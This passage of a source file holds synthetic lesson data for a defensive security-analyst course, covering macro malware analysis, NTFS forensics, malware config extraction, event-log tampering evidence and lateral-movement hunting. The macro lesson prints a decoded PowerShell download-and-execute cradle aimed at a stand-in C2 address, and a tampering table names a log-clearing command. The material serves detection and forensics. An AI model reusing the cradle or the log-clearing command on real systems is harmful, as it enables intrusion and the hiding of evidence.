      },
      {
        label: 'Static triage of an evasive sample — reading without running', source: 'Malware analysis worklog (synthetic training data)',
        kind: 'forensic',
        content: `SAMPLE: doc_macro_sample.docm (SHA256 ef56...)
CASE QUESTION: does the macro execute stage-2 or just
reconnaissance? (Detonation declined: targeted campaign,
opsec-sensitive — passive answer preferred.)

STATIC MACRO ANALYSIS (oletools-class workflow):
 1. extract vbaProject.bin -> decompress streams
 2. obfuscation present: chunked Chr()/string-concat
    assembly, ~40 lines of builder code
 3. DEOBFUSCATION: emulate the string builder (small python
    harness — never execute the sample itself):
    result: URL hxxps://stats-metrics-example[.]net/gate.php
    + powershell -w hidden -enc <base64>
 4. decoded -enc payload (base64 layer):
    IEX(New-Object Net.WebClient).DownloadString(
      'hxxp://198.51.100.20/s2.ps1')
    -> downloader confirmed: stage-2 fetch + memory execution

ANSWER TO THE CASE (without ever running it):
  The macro is a DOWNLOADER: fetches s2.ps1 from the backup
  C2 and executes in-memory. No reconnaissance stage, no
  persistence in the macro itself. The 198.51.100.20
  destination matches the campaign's infrastructure cluster.

DELIVERABLES: 2 new IOCs (gate.php URL, s2.ps1 endpoint),
  detection input (the -enc download-string chain pattern),
  and this analysis record — reproducible by any analyst
  with the sample and the same tools.

WHEN DYNAMIC WOULD STILL BE NEEDED: content of s2.ps1
  (changes server-side), exact post-download behavior —
  static answered the QUESTION; it did not answer everything.`,
        fields: [
          { name: 'the opsec-driven method choice', meaning: 'targeted campaigns justify passive analysis: never run what you can read' },
          { name: 'emulate, never execute', meaning: 'the deobfuscation harness decodes strings without running the malicious code — the safety line' },
          { name: 'ANSWER TO THE CASE', meaning: 'findings phrased against the question asked — plus honest boundaries of what static could not see' },
        ],
        proves: 'Static analysis answering targeted-campaign questions with zero execution risk',
        doesNotProve: 'Runtime behavior — the downloader\'s fetched content evolves server-side; the record says so explicitly',
        correlateWith: ['the campaign infrastructure cluster', 'the detection-engineering input', 'CTI for the gate.php pattern'],
      },
    ],
    interview: [
      'How do you choose static vs dynamic for a packed sample — walk the decision.',
      'Why are packer-layer imports useless for capability claims, and what resolves it?',
      'Deobfuscate a macro safely: what do you never do, and what does the harness do instead?',
    ],
    refs: [
      { label: 'Practical Malware Analysis (Sikorski & Honig) — labs and methodology', note: 'the working analyst\'s RE curriculum' },
      { label: 'oletools documentation (Philippe Lagadec) — VBA analysis toolchain', note: 'the static macro workflow used above' },
    ],
    summary: {
      keyPoints: [
        'The case question selects the analysis path; RE depth is a decision, not a default.',
        'Unpacking: entropy/imports identify the coat; the permission-flip marks the unpack moment; post-unpack imports are the capability truth.',
        'Emulate string-builders, never execute them; static analysis answers targeted-campaign questions opsec-safely.',
        'Outputs are reproducible records: offsets, commands, validated YARA, and stated boundaries.',
      ],
      next: 'Next: digital forensics — disk and memory at full depth, the evidence foundation for the hardest questions.',
    },
  },

  'l3-03': {
    intro: 'Full-depth forensics is L3\'s evidence laboratory: disk images, volume shadow copies, the MFT, the registry hives and memory — examined with the discipline that makes findings stand up to legal scrutiny. The problem this lesson solves: acquire forensically sound images, work the Windows evidence sources at depth (file system timeline, hive analysis, recovery of deleted artifacts), and integrate disk+memory findings into case narratives with chain-of-custody intact.',
    prereqs: ['l2-15', 'l2-16', 'l2-17'],
    baseline: [
      { context: 'Acquisition soundness', normal: 'Write-blocked, hashed (acquisition + verification), documented imaging with tool+version+operator per image', suspicious: 'Live mounts of evidence disks; hashes computed after analysis; "we imaged it" without the acquisition record', note: 'Chain of custody is built at acquisition or never: hash at capture, verify before analysis, document everything' },
      { context: 'Timeline construction from file system', normal: 'MFT-based super-timelines with $SI/$FN separation, source attribution per entry, known-tool noise filtered with documentation', suspicious: 'Explorer-time-based "timelines" ($SI only — the stompable layer); unfiltered megatimelines nobody actually reads', note: 'The MFT is the spine: both timestamp layers, resident data awareness, and filtering that is itself documented' },
      { context: 'Recovery expectations', normal: 'Deleted-file recovery from unallocated space and $LogFile/$UsnJrnl where supported; shadow copies checked before declaring loss', suspicious: '"Deleted means gone" (unallocated + USN journal + VSC all unchecked); or recovery results presented without file-integrity caveats', note: 'Windows keeps multiple resurrection paths (USN journal, VSC, MFT resident data) — checking them is the difference between maybe and answered' },
    ],
    evidence: [
      {
        label: 'The acquisition record — soundness in one page', source: 'Forensic case file (synthetic training data)',
        kind: 'forensic',
        content: `ACQUISITION RECORD — EV-2026-0314-02 (synthetic)

SOURCE: corp-wks-0142, 512 GB NVMe, acquired in-lab with
  hardware write-blocker (model/serial recorded)
METHOD: full physical image (E01), tool+version logged
OPERATOR: [name], [role]; witnessed by [name]
TIMING: imaging started 14:02Z, completed 16:44Z

INTEGRITY:
  acquisition hash (SHA256): 7f3a9c...   computed at imaging
  verification hash (SHA256): 7f3a9c...  recomputed 17:02Z
  MATCH — image integrity established and logged
  working-copy hash (analysis copy): 91bd20... (differences
  expected: E01→raw conversion; both hashes retained)

CHAIN OF CUSTODY (each line: time, actor, action, location):
  16:44  image sealed, evidence bag #4412, lab safe
  17:02  verification + working-copy creation (analyst A)
  09:15+ analysis sessions (analyst A, logged per session)

SCOPE NOTE: memory was acquired SEPARATELY (live, pre-shutdown,
  EV-2026-0314-01) per the response runbook — this record
  covers the DISK acquisition only, deliberately, because
  they have different legal handling.`,
        fields: [
          { name: 'the hash pair (acquisition + verification)', meaning: 'integrity established at capture and re-verified before analysis — the two-point proof' },
          { name: 'working-copy hash separation', meaning: 'analysis copies get their own hashes; originals stay sealed — the working-copy discipline' },
          { name: 'SCOPE NOTE', meaning: 'memory and disk handled as separate evidence items with separate records — different volatility, different custody' },
        ],
        proves: 'Acquisition soundness as a one-page audit artifact — reproducible, verifiable, legally structured',
        doesNotProve: 'That soundness guarantees admissibility — jurisdiction-dependent; soundness guarantees the EVIDENCE is what was captured',
        correlateWith: ['the memory acquisition record (separate)', 'the lab custody log', 'the analysis-session log'],
      },
      {
        label: 'The MFT super-timeline — resurrection paths included', source: 'Forensic analysis worklog (synthetic training data)',
        kind: 'forensic',
        content: `SUPER-TIMELINE EXTRACTION — EV-2026-0314-02 (synthetic)

SOURCES MERGED (per-entry provenance retained):
  MFT ($SI + $FN timestamps, both, always)
  $UsnJrnl (delete/create/rename transactions)
  $LogFile (NTFS transactions)
  Registry hives (SYSTEM, SOFTWARE, SAM, NTUSER.DAT x3)
  Prefetch, Event Logs, SRUM (mounted from the image)

THE ENTRY THAT MATTERED (as it appeared):
  2026-03-12 21:58:33 [$FN create] \\Users\\Public\\locker.exe
    (MFT record 118,442; $SI shows 2023-08-14 — STOMPED;
    $FN + USN journal agree on the real time)
  2026-03-12 22:03:51 [$UsnJrnl] locker.exe RENAME:
    \\Users\\Public\\tmp004.exe -> locker.exe
    (previously staged under an anonymous name)
  2026-03-12 21:56:xx [Prefetch] TMP004.EXE last-run records
    (execution under the ORIGINAL name, pre-rename — the
    stager ran BEFORE the rename, two minutes earlier than
    the amcache-only estimate)

DELETED-ARTIFACT RECOVERY (the resurrection paths):
  unallocated-space carving: 3 staged-then-deleted archives
    (the exfil staging from the L2 case)
  $UsnJrnl: the deletion transaction timestamps for same
  VSC (volume shadow copy, Mar 11): a PRE-ATTACK copy of
    \\Users\\Public\\ — clean baseline for comparison

WHAT THE MERGED TIMELINE ESTABLISHED (for the case):
  attacker staging began 21:56 (not 22:41 as the alert-based
  estimate held), under a rotating file name, with timestomp
  applied AFTER first execution. Every claim above carries
  its per-entry source — the timeline is its own evidence
  index.`,
        fields: [
          { name: '$SI + $FN both, always', meaning: 'the stompable and the anchored timestamp layers side-by-side — the discipline from the L2 lesson, at scale' },
          { name: 'the rename chain (USN + prefetch)', meaning: 'the name-rotation exposed: staged as tmp004, ran, renamed, stomped — four artifacts telling one story' },
          { name: 'VSC as pre-attack baseline', meaning: 'shadow copies as time machines: the clean directory state for comparison' },
        ],
        proves: 'MFT-anchored timeline construction with deleted-artifact recovery — the depth that rewrites case facts',
        doesNotProve: 'That every action is represented — file-system evidence shows FILE effects; memory/network questions need their own sources',
        correlateWith: ['the memory image (running truth)', 'network evidence (flow/pcap)', 'the alert-based estimates (now corrected)'],
      },
    ],
    interview: [
      'What makes an acquisition forensically sound? Name the two-point hash proof.',
      'Walk me through the resurrection paths for a deleted file on NTFS — all of them.',
      'Why does the $FN timestamp outrank $SI, and what four artifacts exposed the rename chain in the example?',
    ],
    refs: [
      { label: 'Brian Carrier — File System Forensic Analysis (NTFS: MFT, $UsnJrnl, $LogFile, resident data)', note: 'the authoritative NTFS forensics text' },
      { label: 'NIST SP 800-86 — forensic integration (acquisition and analysis phases)', note: 'the process framework around the technical depth' },
    ],
    summary: {
      keyPoints: [
        'Soundness is built at acquisition: write-blocking, dual hashes, custody lines, separate records per evidence class.',
        'MFT super-timelines: $SI + $FN per entry, USN/$LogFile transactions, per-entry provenance — the timeline is its own evidence index.',
        'NTFS resurrection: unallocated carving, USN journal, MFT resident data, volume shadow copies — check all before "deleted means gone".',
        'Name-rotation and timestomp patterns expose themselves across artifact classes — cross-referencing is the detection.',
      ],
      next: 'Next: malware config extraction and cluster tracking — from sample to campaign, the bridge between RE and intelligence.',
    },
  },

  'l3-19': {
    intro: 'Malware configs are the campaign\'s fingerprints: C2 lists, timers, campaign IDs, mutexes and version markers embedded in every sample an operator ships. Extracting them at scale turns individual samples into tracked clusters — the bridge between reverse engineering and threat intelligence. The problem this lesson solves: build the config-extraction pipeline (automated for known families, manual-assisted for new ones), cluster samples by extracted config, and maintain the config-to-campaign linkage that powered the tracking decisions in earlier lessons.',
    prereqs: ['l3-04', 'l2-06'],
    baseline: [
      { context: 'Extraction coverage', normal: 'Automated extractors for known families covering the majority of observed samples; manual workflow documented for the remainder', suspicious: 'Config extraction done only for "interesting" cases (campaign visibility collapses to anecdote); extractor outputs trusted without validation samples', note: 'The extractor is a detection with fixtures: every family extractor ships with known-sample validation, and unknown-family samples route to the manual path' },
      { context: 'Config-to-cluster linkage', normal: 'Extracted configs keyed (campaign-id, C2-set, version markers) and joined to the campaign registry automatically', suspicious: 'Configs stored as unstructured sample notes; clustering done by re-reading old reports; campaign-id namespaces conflated across families', note: 'The L3-05 cluster-split evidence (config namespaces) exists only when configs are structured data — this pipeline is what makes it queryable' },
      { context: 'Shared-component honesty', normal: 'Cluster claims distinguish operator-owned config values from shared/purchased components (public packers, bought loaders)', suspicious: 'Clusters merged on shared BOH components — the malware-supply-chain conflation that inflates campaigns', note: 'The parsimony rule from campaign tracking, operationalized: shared public components are the null hypothesis for similarity; operator config is the discriminating evidence' },
    ],
    evidence: [
      {
        label: 'The extraction pipeline, end to end', source: 'Config-extraction pipeline documentation (synthetic training data)',
        kind: 'forensic',
        content: `PIPELINE: sample → config → cluster registry [SYNTHETIC]

STAGE 1 — INGEST: every unique sample hash from cases,
  sandboxes and the ISAC feed enters the pipeline (~40/day).

STAGE 2 — FAMILY IDENTIFICATION (fast triage):
  YARA family rules (the validated set) route 85% to their
  extractors; unknowns queue for the manual path.

STAGE 3 — EXTRACTION (two paths):
  automated: family extractor (documented offsets/format
    per family version) e.g. ExampleLoader v2:
    { c2: ["203.0.113.99:443"], backup: ["198.51.100.44:8080"],
      campaign_id: "H3x0R", sleep: 720, version: 2 }
    validated against 6 known fixtures per run (CI).
  manual-assisted: analyst runs the L3-04 unpack workflow,
    documents offsets, ships a new extractor + fixtures —
    the pipeline GROWS from novel samples (median
    turnaround: 2 days; 3 extractors added this quarter).

STAGE 4 — CLUSTER LINKAGE (the registry join):
  config keys: (campaign_id, c2-neighborhood, version)
  -> auto-join to campaign registry C-118 (the L3-05
    dossier); disagreements (new c2-neighborhood with same
    campaign-id) queue for analyst review — that queue is
    where infrastructure generations and cluster splits get
    noticed FIRST.

STAGE 5 — FEEDBACK: extracted C2s flow to detection
  (retro-hunt + forward watch) same-day; weekly digest to
  the campaign registry maintainers.

OPERATING NUMBERS: 40/day in; 85% auto-extracted; ~3
  disagreements/day queued (mostly benign: new C2
  generations); the pipeline caught the C-121 split's
  namespace divergence 11 days before the manual analysis
  formalized it.`,
        fields: [
          { name: 'STAGE 2 + fixtures', meaning: 'family YARA with CI validation: extraction is engineered content, not artisanal reading' },
          { name: 'the manual path shipping extractors', meaning: 'the pipeline grows: novel samples become automated coverage within days — the compounding asset' },
          { name: 'the disagreement queue', meaning: 'config-vs-registry conflicts surface infrastructure generations and cluster splits before manual analysis finds them' },
        ],
        proves: 'Config extraction as an industrial pipeline feeding campaign tracking and detections same-day',
        doesNotProve: 'That all families yield configs — some encrypt them with per-build keys; those route to the RE tier and the pipeline records the gap',
        correlateWith: ['the campaign registry (L3-05)', 'the YARA fixture corpus', 'detection retro-hunts on extracted C2s'],
      },
      {
        label: 'The shared-component conflation, caught and corrected', source: 'Campaign tracking records (synthetic training data)',
        kind: 'other',
        content: `REVIEW FINDING — the conflation that almost merged two
campaigns [SYNTHETIC]

WHAT THE PIPELINE FLAGGED: 14 new samples whose configs
  matched campaign C-118 on 3 of 4 keys (sleep pattern,
  mutex naming, version marker) BUT showed a completely
  different campaign-id namespace ("F1N" vs "H3x0R") and a
  disjoint C2 neighborhood.

THE INVESTIGATION (two hypotheses, tested):
 H1: same operator, new campaign generation (supported by
    3/4 key agreement)
 H2: different operator, SHARED COMPONENT (supported by the
    disjoint infrastructure + different campaign-ids)

THE DISCRIMINATING EVIDENCE:
 - code overlap analysis (the L3-04 static craft): the
   3 agreeing keys live in a MODULE present in both —
   module boundaries traced: a purchased LOADER component
   (sold/stolen builder, public reporting documents its
   availability)
 - the differing keys (campaign-id, C2) are OPERATOR-set
   per deployment, not module defaults
 - victimology: the 14 target a different sector entirely

VERDICT: H2 — shared commercial loader, different operators.
  The 14 samples seeded NEW cluster C-127; the 3 shared keys
  moved from "operator evidence" to "component evidence" in
  the clustering rules (a permanent pipeline improvement).

THE LESSON (recorded in the clustering playbook):
  config fields are not equal: module-default values are
  SHARED-COMPONENT evidence; operator-set values are
  OPERATOR evidence. Cluster on the operator-set fields;
  document the module-default fields as component lineage.
  The malware economy sells capabilities — similarity in
  purchased parts is the null hypothesis, not a campaign.`,
        fields: [
          { name: 'the 3-of-4-keys flag', meaning: 'the pipeline\'s disagreement queue surfacing exactly the pattern that needed judgment' },
          { name: 'the module-boundary trace', meaning: 'static RE answering WHICH parts of the config belong to the component vs the operator — the decisive question' },
          { name: 'the recorded rule', meaning: 'operator-set vs module-default: the clustering doctrine that prevents future conflations, permanent and queryable' },
        ],
        proves: 'The shared-component conflation handled with evidence: module lineage separated from operator identity',
        doesNotProve: 'That operator-set fields never collide by coincidence — they can; the multi-key requirement (disjoint infra + different ids) is the guard',
        correlateWith: ['the component-lineage documentation', 'public reporting on the loader market', 'the new C-127 cluster record'],
      },
    ],
    interview: [
      'Walk me through the config-extraction pipeline — the stages, the fixtures, and where analysts intervene.',
      'Why are module-default config fields dangerous for clustering, and what is the discriminating evidence?',
      'How did the pipeline surface a cluster split before manual analysis?',
    ],
    refs: [
      { label: 'MITRE ATT&CK malware documentation and public malware-config research (e.g., config-extraction tooling literature: CAPE/MWCP-class)', note: 'the extraction tooling ecosystem this pipeline industrializes' },
      { label: 'Public reporting on malware builder/kit markets (vendor and research publications)', note: 'the supply-chain reality behind the shared-component doctrine' },
    ],
    summary: {
      keyPoints: [
        'Configs are structured pipeline products: automated extraction with fixtures, manual path shipping new extractors.',
        'Cluster on operator-set fields (campaign-ids, C2 sets); module-defaults are component lineage — the supply-chain null hypothesis.',
        'The config-vs-registry disagreement queue surfaces generations and splits before manual analysis.',
        'Extracted C2s feed detections same-day; the pipeline compounds (new families become automated coverage).',
      ],
      next: 'Next: event log forensics at depth — evtx internals, carving, and the traces tampering cannot reach.',
    },
  },

  'l3-20': {
    intro: 'Windows event logs are structured binary records (evtx) with their own file system semantics — and a surprising amount of recoverable history in the margins: deleted records in slack space, tracking files that reveal record-number gaps, and the fixed offsets attackers must rewrite to hide clearing. The problem this lesson solves: parse evtx at depth, carve deleted records, quantify gaps with the tracking-file math, and recover what a defender with only the Event Viewer would call gone.',
    prereqs: ['l2-16', 'l3-03'],
    baseline: [
      { context: 'evtx file state', normal: 'Current + archived logs, tracking files (.txf) consistent with record counts', suspicious: 'Missing archived logs the retention policy says should exist; tracking-file/record-count mismatches; logs with new file signatures but old file times', note: 'The signature-vs-timestamp mismatch is a strong clearing indicator: recreated files carry fresh signatures that disagree with their claimed ages' },
      { context: 'Record recovery expectations', normal: 'Deleted-record carving from unallocated evtx pages succeeds where slack holds intact chunk data', suspicious: 'Treating the visible log as the complete log; declaring unrecoverable without carving the unallocated space', note: 'Selective deletion leaves neighbors in slack — carved fragments routinely prove what "the log no longer contains"' },
      { context: 'Gap quantification', normal: 'Record-number ranges missing with rollover/clear events explaining them', suspicious: 'Interior gaps without matching lifecycle events — the selective-deletion signature at file-system depth', note: 'The tracking-file math from L2, extended: evtx metadata gives you the ledger that makes absence provable' },
    ],
    evidence: [
      {
        label: 'evtx anatomy — the fields that make tampering visible', source: 'Forensic analysis worklog (synthetic training data)',
        kind: 'forensic',
        content: `EVTX INTERNALS (what the analyst reads at depth):

FILE HEADER (4096 bytes):
  magic ELF_FILE\x00; current_chunk_number; next_record_id;
  flags (dirty/clear)
  -> THE LEDGER: next_record_id vs the last record actually
     present — a mismatch = records removed WITHOUT a clear
     event (selective deletion leaves this scar)

CHUNKS (4096-byte aligned, each with header + records):
  chunk header: first/last event record numbers
  -> cross-chunk continuity check: chunk N's last vs chunk
     N+1's first must be consecutive; gaps INSIDE a file are
     carvable-or-provable absent

RECORDS: size-prefixed (size before AND after, matching),
  event-record-id, timestamp, per-provider content

CASE APPLICATION (synthetic, the INC-2299 DC):
  Security.evtx header: next_record_id = 118,741
  last record physically present: 118,740 — CONSISTENT
  with the post-clear state (the 1102 event at 02:50)
  + carved from unallocated chunk slack: 14 record
    FRAGMENTS (headers intact, content partial) spanning
    record-ids 118,236-118,251 — INSIDE the "cleared" range
  + 3 fragments reconstructible to readable events:
    118,241: 4624 type 3, svc_backup, source 10.10.24.31
    118,247: 5145, share access, \\\\srv-fin-db-03\\finance$
    118,249: 4624 type 3, svc_backup (again)
  -> the cleared window contained svc_backup activity from
     the compromised workstation: the attacker's own logon
     record, resurrected from slack.`,
        fields: [
          { name: 'next_record_id ledger', meaning: 'the header\'s counter vs physical content — the arithmetic that exposes deletion without clearing' },
          { name: 'cross-chunk continuity', meaning: 'chunk-boundary record numbers must be consecutive — interior gaps localized to carvable pages' },
          { name: 'carved fragments', meaning: 'slack-space records: partial but admissible — 3 of 14 reconstructed to readable events inside the "cleared" window' },
        ],
        proves: 'evtx depth analysis recovering attacker activity from a cleared log — the resurrection the Event Viewer cannot do',
        doesNotProve: 'Complete reconstruction — fragments are partial by nature; 3 readable of 14 carved is a typical yield, documented as such',
        correlateWith: ['the 1102 clearing event (timeline anchor)', 'the carve tooling and its session log', 'the svc_backup account history elsewhere'],
      },
      {
        label: 'The tampering taxonomy — what each technique leaves', source: 'Forensic reference (synthetic training data)',
        kind: 'other',
        content: `TAMPERING TECHNIQUE          WHAT IT LEAVES BEHIND
-----------------------     --------------------------------
Clear (wevtutil cl)         1102 (Security) / 104 (System)
                            event firing DURING the clear;
                            recreated-file signature/age
                            mismatch
Selective record delete     record-number ledger mismatch;
(via tooling)               chunk-continuity gaps; fragments
                            in slack (carvable)
Disable audit policy        4719 (policy changed) at the
                            moment of disabling; the policy-
                            change events THEMSELVES audit
Stop/clear the forwarder    forwarder-side heartbeat gap
                            (provider-side evidence the host
                            cannot touch)
Timestamp manipulation      host-clock skew vs reference
                            events (NTP-disciplined infra
                            disagrees with host times);
                            $SI/$FN divergence on the files
                            involved
Delete the .evtx file       file-system resurrection paths
                            (MFT record, USN journal, VSC)
                            for the deleted log itself

THE PATTERN: every erasure technique creates at least one
artifact class it does not control — clear fires an event,
deletion leaves ledger math, policy changes audit themselves,
and file deletion meets NTFS resurrection. Tamper-proof logs
do not exist; tamper-EVIDENT logs are a discipline of
checking each scar.

HUNTING THE TAXONOMY (scheduled):
  weekly: 1102/104 outside maintenance windows; 4719 events;
  ledger mismatches (next_record_id audit); forwarder
  heartbeat continuity. Four queries, all scars covered.`,
        fields: [
          { name: 'the technique→scar table', meaning: 'each tampering class mapped to its unavoidable residue — the reference that drives the scheduled checks' },
          { name: 'the forwarder row', meaning: 'the one scar recorded OUTSIDE the host: provider-side evidence the attacker on the host cannot reach' },
          { name: 'the scheduled four-query block', meaning: 'the taxonomy operationalized as a weekly hunt — each scar has a check' },
        ],
        proves: 'The tamper-evident discipline: knowing and monitoring every erasure residue class',
        doesNotProve: 'That scars guarantee detection of the underlying activity — scars prove TAMPERING; the activity itself may still be unrecoverable',
        correlateWith: ['the weekly scheduled hunts', 'forwarder-side retention (off-host evidence)', 'NTP/reference infrastructure'],
      },
    ],
    interview: [
      'What is the record-number ledger in evtx, and what does its mismatch prove?',
      'Explain selective deletion vs clearing — the different scars each leaves and the different evidence they require.',
      'How do you recover records from a cleared Security log? Realistic yield expectations.',
    ],
    refs: [
      { label: 'MSDN — MS-EVTX event log file format specification (Microsoft Open Specifications)', note: 'the binary format, from the source' },
      { label: 'Evtx parsing/carving research (e.g., williballenthin/evtx tooling and associated write-ups)', note: 'the practical tooling and its documented carve capabilities' },
    ],
    summary: {
      keyPoints: [
        'evtx internals: header ledger, chunk continuity, size-prefixed records — the math behind provable absence.',
        'Clearing fires 1102/104; selective deletion leaves ledger mismatch + carvable slack fragments.',
        'Deleted .evtx files meet the NTFS resurrection paths (MFT/USN/VSC) like any other file.',
        'Tamper-evidence is a monitored discipline: four scheduled scar-checks cover the taxonomy.',
      ],
      next: 'Next: identity abuse and lateral movement hunting — the domain-scale hunt for the paths attackers take between hosts.',
    },
  },

  'l3-14': {
    intro: 'Lateral movement hunting works the graph the attacker must walk: authentication edges between hosts, tickets, sessions and admin-share usage — at domain scale, across weeks of history. The problem this lesson solves: hunt identity abuse and movement patterns (pass-the-hash shapes, ticket reuse, remote-service execution chains) with graph-aware queries, and build the domain context (tiering, admin topology) that turns raw edges into findable anomalies.',
    prereqs: ['l2-07', 'l3-02', 'l3-13'],
    baseline: [
      { context: 'Domain authentication graph', normal: 'Stable, role-shaped edges: users → their daily systems, service accounts → their services, admin paths respecting tiering', suspicious: 'Edges violating tier topology (workstation-context credentials authenticating TO tier-0), lateral fan-out (one host collecting credentials for many accounts), new edges to critical assets', note: 'The graph is learnable: build the topology model (tiers, expected edges) first, then hunt the violations — edges are only anomalous against structure' },
      { context: 'Ticket usage patterns', normal: 'Kerberos tickets used near where they were requested; TGS lifetimes respected', suspicious: 'Tickets used on hosts far from the requesting context; TGT requests for many accounts from one host; ticket reuse timing inconsistent with the account\'s session reality', note: 'The 4769-to-4624 join is the movement detector: WHERE tickets get USED names the path, requests alone only name intent' },
      { context: 'Remote-execution chains', normal: 'Admin tooling (RDP, PSRP, SCCM) from management hosts to targets, per change cadence', suspicious: 'Remote-service installs (7045) from non-management sources; WMI/task-based execution crossing tiers; PSExec-style ADMIN$ + service chains outside deployment windows', note: 'Movement needs EXECUTION, not just authentication — join the auth edge to the execution evidence to separate browsing from acting' },
    ],
    evidence: [
      {
        label: 'The tier-violation hunt — graph queries at domain scale', source: 'Hunt query development (synthetic training data)',
        kind: 'query',
        content: `DOMAIN CONTEXT (built first — the hunt's foundation):
  tier-0: DCs, identity systems (5 hosts)
  tier-1: servers, critical apps (112 hosts)
  tier-2: workstations (1,214 hosts)
  expected edges: user→workstation (daily), admin→mgmt→tier-1
    (via jump hosts only), service accounts→their targets

HUNT H-2026-27 — "authentication edges violating tier topology"
QUERY (the 4624 graph, filtered by tier logic):
  index=auth EventCode=4624 earliest=-14d
  | lookup tier(src_host) as src_tier
  | lookup tier(dst_host) as dst_tier
  | where src_tier == "tier-2" and dst_tier == "tier-0"
     and LogonType in (3, 10)          <- network/RDP from
                                        workstations INTO
                                        tier-0
  | stats count by user, src_host, dst_host
  | where count >= 2                    <- repeated, not
                                        single typo-events

RESULTS: 3 edges.
  edge-1: 9 logons, svc_backup → dc-01 from corp-wks-0142
    (the INC-2262/2299 compromised host) -> CASE CONFIRMED:
    the stolen credential crossing into tier-0 — this is the
    movement the 506-record gap had hidden.
  edge-2: 4 logons, j.moreau (helpdesk) → dc-02 from his
    workstation -> policy violation (should use jump host);
    escalated to identity team, not an intrusion.
  edge-3: 2 logons, monitoring agent → dc-03 from its poller
    (tier mislabel in the CMDB — the poller is tier-1) ->
    CMDB fix filed.

WHY THE TOPOLOGY MODEL MATTERS: without tiers, edge-1 is one
of 2.1M authentication edges. With tiers, it is one of three
workstation→tier-0 repeats in two weeks — findable by a
query any L2 can write, once the domain model exists.`,
        fields: [
          { name: 'the domain-context block', meaning: 'tiers and expected edges built BEFORE the query — the foundation that makes anomalies few' },
          { name: 'the three-edge result set', meaning: 'the honest yield: one intrusion, one policy violation, one data error — all real findings, one security case' },
          { name: 'the closing WHY', meaning: 'the leverage argument: graph structure converts millions of edges into three reviewable rows' },
        ],
        proves: 'Tier-topology hunting as the high-leverage domain hunt — simple queries, powerful because of the model',
        doesNotProve: 'That tier-respecting movement is benign — intrusions also walk legitimate paths; this hunt covers violations, not all movement',
        correlateWith: ['the tier model maintenance (CMDB accuracy)', 'the 4769-usage joins', 'the identity team\'s policy enforcement'],
      },
      {
        label: 'The stolen-credential usage shape — request vs use, joined', source: 'Hunt program records (synthetic training data)',
        kind: 'query',
        content: `HUNT H-2026-28 — "tickets used far from where they
were requested" (the movement signature)

QUERY:
  index=auth earliest=-14d
  | eval pair = coalesce(TargetUserName, user)
  | join pair, _time tolerance=5m
      [search index=auth EventCode=4769 earliest=-14d
       | rename TargetUserName as pair ]
  | where isnotnull(dst_host_of_use)
    and src_host_of_request != host_of_use
    and tier_of(host_of_use) < tier_of(src_host_of_request)
      <- usage moved UP-tier from request context
  | stats dc(host_of_use) as hosts_used, values(ServiceName)
      as services by pair, src_host_of_request

RESULT (the shape that matters):
  svc_backup: requested from corp-wks-0142 (tier-2), USED on
    4 tier-1 servers + dc-01 (tier-0), services: HOST, cifs,
    LDAP — an 8-minute sweep, 03:12-03:20, all four hosts
    sequentially. NO interactive logons, no 4624 type 2:
    pure service-ticket movement, the pass-the-ticket shape.

  CORROBORATION (what made this a case, not a lead):
  - the request host = the INC-2299 compromised workstation
  - timing inside the pre-encryption window
  - service set matches the staging behavior reconstructed
    from SRUM/flows
  -> case joined to the campaign; the movement map is now:
    wks-0142 -> 4 servers (staging) -> dc-01 (credential
    location: likely DCSync attempt — GPO-audit event at
    03:19 checked; directory-replication events absent:
    NOT confirmed, recorded as open)`,
        fields: [
          { name: 'request-vs-use join', meaning: 'the movement detector: ticket geography between issuance and consumption, tier-aware' },
          { name: 'the no-interactive-logons note', meaning: 'pure service-ticket movement is the quiet shape — invisible to interactive-logon monitoring' },
          { name: 'the honest open item', meaning: 'DCSync checked and NOT confirmed — the map records the boundary, not a guess' },
        ],
        proves: 'The ticket-usage hunt producing a defensible movement map with corroboration and stated limits',
        doesNotProve: 'The DCSync question — absence of directory-replication events bounds the claim; attackers aware of that audit can avoid triggering it',
        correlateWith: ['the campaign timeline', 'DC replication-audit configuration', 'the tier model'],
      },
    ],
    interview: [
      'Why build the tier model before writing movement queries? What does it do to the result set?',
      'Explain the request-vs-use ticket join and the shape it detects.',
      'What is the pass-the-ticket movement shape, and why does interactive-logon monitoring miss it?',
    ],
    refs: [
      { label: 'Microsoft — tiered administration model documentation (Microsoft Learn, ESAE/tiering guidance)', note: 'the topology concept the hunt encodes' },
      { label: 'MITRE ATT&CK — Use Alternate Authentication Material (pass-the-hash/ticket), Remote Services technique pages', note: 'the technique taxonomy with detection notes' },
    ],
    summary: {
      keyPoints: [
        'The tier model (topology + expected edges) is the foundation; violation queries are then simple and their results few.',
        'Ticket request-vs-use joins detect movement: usage geography and tier direction, not just issuance.',
        'Service-ticket-only movement (no interactive logons) is the quiet shape — hunt it explicitly.',
        'Hunt output includes policy violations and CMDB errors — all real findings; classify them, do not discard them.',
      ],
      next: 'Next: network and C2 hunting — DNS anomalies, beaconing analytics and rare destinations from the wire side.',
    },
  },

  'l3-15': {
    intro: 'Network hunting sees what endpoints miss: the conversations of malware without an agent, the DNS behavior of compromised resolvers, the long-interval C2 that individual-alert logic never assembles. The problem this lesson solves: hunt DNS anomalies (volume, entropy-in-context, NXDOMAIN patterns), beaconing at scale (the periodicity craft applied estate-wide), and rare-destination concentration — with the network telemetry stack you actually have, and honest statements about what encrypted traffic hides.',
    prereqs: ['l2-03', 'l3-02', 'l3-18'],
    baseline: [
      { context: 'DNS volume and pattern baselines', normal: 'Per-host query volumes fitting role; resolver traffic to sanctioned resolvers; NXDOMAIN rates low and stable', suspicious: 'Query volume spikes per host; high NXDOMAIN ratios (dictionary-generated domains); TXT-record concentration; single-label or raw-IP-adjacent lookups', note: 'DNS baselines are per host-role and per protocol-shape: TXT-heavy from a workstation is unusual regardless of volume' },
      { context: 'Entropy claims in DNS', normal: 'High-entropy labels in legitimate contexts (CDN subdomains, cache-busters, DKIM selectors)', suspicious: 'High-entropy labels + high query rate + consistent domain + response-size patterns — the combination that tunneling actually produces', note: 'The master-prompt rule operationalized: entropy alone proves nothing; the verdict needs volume, response shape and destination context together' },
      { context: 'Long-interval C2', normal: 'Periodic-but-benign: monitoring agents, update checkers, license servers — all with named destinations', suspicious: 'Periodic contact to raw IPs or young domains, at intervals no business process explains, from processes that lack update-server lineage', note: 'The beaconing math from L3-02 at hunting scale: periodicity + destination rarity + attribution — three legs, never one' },
    ],
    evidence: [
      {
        label: 'The DNS tunneling assessment — entropy in full context', source: 'Hunt program records (synthetic training data)',
        kind: 'dns',
        content: `HUNT H-2026-31 — "DNS as a channel"
FLAGGED (initial signal): host 10.10.24.31 issuing TXT
